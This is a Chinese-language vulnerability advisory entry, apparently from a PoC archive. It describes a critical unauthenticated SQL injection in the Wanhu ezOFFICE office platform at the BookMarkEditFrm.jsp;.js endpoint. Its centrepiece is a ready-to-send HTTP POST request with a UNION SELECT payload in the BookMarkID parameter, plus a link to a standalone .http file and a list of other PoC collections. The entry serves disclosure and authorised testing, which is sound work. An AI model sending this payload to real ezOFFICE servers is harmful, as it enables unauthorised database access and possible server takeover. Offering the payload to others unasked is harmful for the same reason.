---
title: 万户 ezOFFICE /defaultroot/public/iWebOfficeSign/BookMark/BookMarkEditFrm.jsp;.js SQL 注入漏洞
cve: ''
severity: 严重
type: SQL注入
vendor: 万户
product: 万户ezOFFICE
published: '2025-02-14'
poc: Public
language: http
source: https://gobysec.net/updates#Wanhu
biupoc_url: https://poc.biu.life/ti/RRZlj_vXy1Lcvczw5xIZICbSLpYq-yj8R3HnG3LrGJhnhMbh8VtT55D1J53xmx_hMoKtPQJau9O20OwEfzmPUv3EyorzgAVPpCQuYCTOGDKINytzLaToXytHQlmfOAhGavIYlkbyuU-lQIVsgwJzEsA6Hpeo
references:
- https://github.com/adysec/POC/blob/main/wpoc/%E4%B8%87%E6%88%B7OA/%E4%B8%87%E6%88%B7ezoffice%E5%8D%8F%E5%90%8C%E5%8A%9E%E5%85%AC%E5%B9%B3%E5%8F%B0SignatureEditFrm%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/3340483.html
- https://blog.csdn.net/mashiro_hibiki/article/details/143382868
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E4%B8%87%E6%88%B7OA/%E4%B8%87%E6%88%B7ezOFFICE%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3filesendcheck_gd.jsp%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://mrxn.net/jswz/defaultroot-ezOFFICE-DocumentHistory-sqli.html
- https://blog.csdn.net/jd_cx/article/details/148089293
- https://github.com/Threekiii/Awesome-POC/blob/master/OA%E4%BA%A7%E5%93%81%E6%BC%8F%E6%B4%9E/%E4%B8%87%E6%88%B7OA%20DocumentEdit.jsp%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
---

# 万户 ezOFFICE /defaultroot/public/iWebOfficeSign/BookMark/BookMarkEditFrm.jsp;.js SQL 注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/RRZlj_vXy1Lcvczw5xIZICbSLpYq-yj8R3HnG3LrGJhnhMbh8VtT55D1J53xmx_hMoKtPQJau9O20OwEfzmPUv3EyorzgAVPpCQuYCTOGDKINytzLaToXytHQlmfOAhGavIYlkbyuU-lQIVsgwJzEsA6Hpeo) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：SQL注入
- **影响产品**：万户ezOFFICE
- **收录日期**：2025-02-14
- **PoC 状态**：Public

## 描述

万户OA ezoffice 是万户网络推出的一款中高端市场的 OA 协同办公软件产品，提供统一的基础管理平台，实现用户数据统一管理、权限分配和身份认证。该漏洞存在于 /defaultroot/public/iWebOfficeSign/BookMark/BookMarkEditFrm.jsp;.js 接口中，未授权的攻击者可以通过 SQL 注入获取数据库权限，进一步利用可能获取服务器权限，导致敏感信息泄露和系统被完全控制。

## PoC

```http
POST /defaultroot/defaultroot/public/iWebOfficeSign/BookMark/BookMarkEditFrm.jsp;.js HTTPS/1.1
Host: 
User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36
Content-Length: 140
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Encoding: gzip, deflate, br
Accept-Language: zh-CN,zh;q=0.8,zh-TW;q=0.7,zh-HK;q=0.5,en-US;q=0.3,en;q=0.2
Cache-Control: max-age=0
Content-Type: application/x-www-form-urlencoded

BookMarkID=-42734+UNION+ALL+SELECT+NULL%2CNULL%2Cconcat%280x7e%2C%28select+42734*42734%29%2C0x7e%29%2CNULL%2CNULL%2CNULL--+aqlc&moduleType=1
```

独立文件：[`pocs/2025/2025_万户-ezoffice-defaultroot-public-iwebofficesign-bookmark-bookmarkeditfrm-jsp-js-sql-注入漏洞.http`](../../pocs/2025/2025_万户-ezoffice-defaultroot-public-iwebofficesign-bookmark-bookmarkeditfrm-jsp-js-sql-注入漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#Wanhu
- https://github.com/adysec/POC/blob/main/wpoc/%E4%B8%87%E6%88%B7OA/%E4%B8%87%E6%88%B7ezoffice%E5%8D%8F%E5%90%8C%E5%8A%9E%E5%85%AC%E5%B9%B3%E5%8F%B0SignatureEditFrm%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/3340483.html
- https://blog.csdn.net/mashiro_hibiki/article/details/143382868
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E4%B8%87%E6%88%B7OA/%E4%B8%87%E6%88%B7ezOFFICE%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3filesendcheck_gd.jsp%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://mrxn.net/jswz/defaultroot-ezOFFICE-DocumentHistory-sqli.html
- https://blog.csdn.net/jd_cx/article/details/148089293
- https://github.com/Threekiii/Awesome-POC/blob/master/OA%E4%BA%A7%E5%93%81%E6%BC%8F%E6%B4%9E/%E4%B8%87%E6%88%B7OA%20DocumentEdit.jsp%20SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
